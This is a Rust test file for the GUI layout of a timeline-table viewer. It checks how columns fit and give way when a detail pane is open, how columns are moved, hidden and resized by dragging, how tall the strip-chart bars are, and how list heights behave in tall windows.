
#[test]
fn at_1280_by_720_with_the_detail_open_the_table_does_not_move_sideways() {
    let d = dir("win_narrow");
    let p = write(&d, "t.csv", &body(80, "\n"));
    let mut w = Win::sized(StartOptions { timelines: vec![p], ..Default::default() }, vec2(1280.0, 720.0));
    w.click_row(2);
    w.frame();
    assert!(w.app.detail_open && w.cursor().is_some());
    assert_eq!(w.app.hscroll, 0.0);
    let laid = grid::layout(&w.app.shown_columns(), w.app.table_rect.width() - 12.0, &w.app.widths, w.app.fit);
    assert!(laid.total <= w.app.table_rect.width() - 12.0 + 0.5, "the columns fit: {} in {}", laid.total, w.app.table_rect.width());
    assert!(!w.app.gave_way.is_empty(), "some gave way");
    for c in [Col::Time, Col::Path, Col::Key, Col::Detail, Col::Hunt, Col::Verdict] {
        assert!(laid.cols.contains(&c), "{c:?} is read at this size: {:?}", laid.cols);
    }
    let width_of = |c: Col| laid.cols.iter().position(|x| *x == c).map(|i| laid.edges[i].1).unwrap();
    assert!(width_of(Col::Path) >= 171.5 && width_of(Col::Time) >= 149.5, "{laid:?}");
    // the detail closed: they are back
    w.key(Key::Enter);
    w.frame();
    assert!(w.app.gave_way.is_empty(), "{:?}", w.app.gave_way);
    // asked not to fit: every column, and the table moves sideways
    w.key(Key::Enter);
    w.app.fit = false;
    w.frame();
    assert!(w.app.gave_way.is_empty());
    let laid = grid::layout(&w.app.shown_columns(), w.app.table_rect.width() - 12.0, &w.app.widths, false);
    assert!(laid.total > w.app.table_rect.width());
}

#[test]
fn a_column_is_moved_and_taken_out_and_the_usual_ones_come_back() {
    let (mut w, _) = Win::on("columns_move", 30);
    let at = |w: &Win, c: Col| w.app.columns.iter().position(|x| *x == c).unwrap();
    let object = at(&w, Col::Path);
    w.app.do_action(Action::MoveColumn(Col::Path, -1));
    assert_eq!(at(&w, Col::Path), object - 1);
    assert_eq!(at(&w, Col::Area), object, "the one it went past took its place");
    w.app.do_action(Action::MoveColumn(Col::Path, 1));
    assert_eq!(w.app.columns, DEFAULT_COLUMNS.to_vec(), "and back");
    w.app.do_action(Action::MoveColumn(Col::Time, -1));
    assert_eq!(at(&w, Col::Time), 0, "the first stays the first");
    let last = *w.app.columns.last().unwrap();
    w.app.do_action(Action::MoveColumn(last, 1));
    assert_eq!(*w.app.columns.last().unwrap(), last);
    w.app.do_action(Action::HideColumn(Col::Computer));
    assert!(!w.app.columns.contains(&Col::Computer));
    // a column that is not in the table now (empty in this timeline) is gone past by a move
    let d = dir("win_columns_past");
    let p = write(&d, "t.csv", &format!("{}\n{}\n", header(), row("2026-11-03T00:00:00Z", &R { area: "", ..Default::default() })));
    let mut bare = again(&p);
    assert!(!bare.app.shown_columns().contains(&Col::Area));
    bare.app.do_action(Action::MoveColumn(Col::Path, -1));
    assert!(at(&bare, Col::Path) < at(&bare, Col::User), "{:?}", bare.app.columns);
    // the last column is never taken out
    w.app.columns = vec![Col::Time];
    w.app.do_action(Action::HideColumn(Col::Time));
    assert_eq!(w.app.columns, vec![Col::Time]);
}

#[test]
fn the_edge_of_a_column_name_is_dragged_to_size_it_and_the_detail_too() {
    let (mut w, _) = Win::on("columns_drag", 30);
    w.frame();
    let r = w.app.table_rect;
    let cols = w.app.shown_columns();
    let laid = grid::layout(&cols, r.width() - 12.0, &w.app.widths, w.app.fit);
    let k = laid.cols.iter().position(|c| *c == Col::User).unwrap();
    let edge = pos2(r.left() + laid.edges[k].0 + laid.edges[k].1 - 3.0, r.top() - 14.0);
    let before = laid.edges[k].1;
    w.drag(edge, edge + vec2(40.0, 0.0));
    let now = *w.app.widths.get(&Col::User).expect("sized by hand");
    assert!((now - (before + 40.0)).abs() < 6.0, "{before} -> {now}");
    // the detail: narrower and wider within what the window allows
    assert_eq!(detail::width_in(1500.0, None), 420.0);
    assert_eq!(detail::width_in(1280.0, None), 1280.0 * 0.28);
    assert_eq!(detail::width_in(1000.0, None), 330.0);
    assert_eq!(detail::width_in(1500.0, Some(100.0)), detail::LEAST);
    assert!((detail::width_in(1500.0, Some(5000.0)) - 900.0).abs() < 0.01);
    assert_eq!(detail::width_in(1500.0, Some(480.0)), 480.0);
}

#[test]
fn the_bars_of_the_strip_end_below_the_words_above_them() {
    for size in [vec2(1280.0, 720.0), vec2(1500.0, 940.0), vec2(3840.0, 2160.0)] {
        let d = dir("win_strip_room");
        let p = write(&d, "t.csv", &body(300, "\n"));
        let mut w = Win::sized(StartOptions { timelines: vec![p], ..Default::default() }, size);
        w.frame();
        let bars = w.app.strip_rect;
        // the strip is a band of a set height: the words have their line at its top, then
        // a gap, then the bars; the times are under the bars
        let most = strip::HEIGHT - 6.0 - strip::WORDS - strip::GAP - 16.0;
        assert!(bars.height() <= most + 0.5 && bars.height() >= 40.0, "{size:?}: the bars are {} high, {most} is their room", bars.height());
        // a line of words and air under it
        const _: () = assert!(strip::WORDS >= 20.0 && strip::GAP >= 6.0);
        // and the table starts under the strip, not under its bars
        assert!(w.app.table_rect.top() > bars.bottom() + 16.0, "{size:?}");
    }
}

#[test]
fn in_a_tall_window_the_lines_of_a_summary_fill_the_list_down_to_its_end() {
    let (mut w, _) = Win::on("groups_tall", 300);
    w.size = vec2(1500.0, 2000.0);
    w.key(Key::P);
    w.app.do_action(Action::Level(Level::File));
    w.settle();
    w.frame();
    w.frame();
    assert!(groups::listed(&w.app) >= 200, "more lines than fit: {}", groups::listed(&w.app));
    // a click near the end of the list lands on a line: the lines go down to there
    assert_eq!(w.app.group_picked, None);
    w.click(pos2(400.0, 1930.0));
    let picked = w.app.group_picked.expect("a line under a click at the end of the list");
    assert!(picked >= 50, "the line there is one far down the list: {picked}");
}

#[test]
fn the_line_that_says_not_every_line_is_listed_has_its_room_under_the_list() {
    assert_eq!(groups::list_height(600.0, false), 600.0);
    assert_eq!(groups::list_height(600.0, true), 600.0 - groups::NOTE_H);
    // a line of text fits
    const _: () = assert!(groups::NOTE_H >= 20.0);
    assert_eq!(groups::list_height(10.0, true), 30.0, "never less than one line");
}
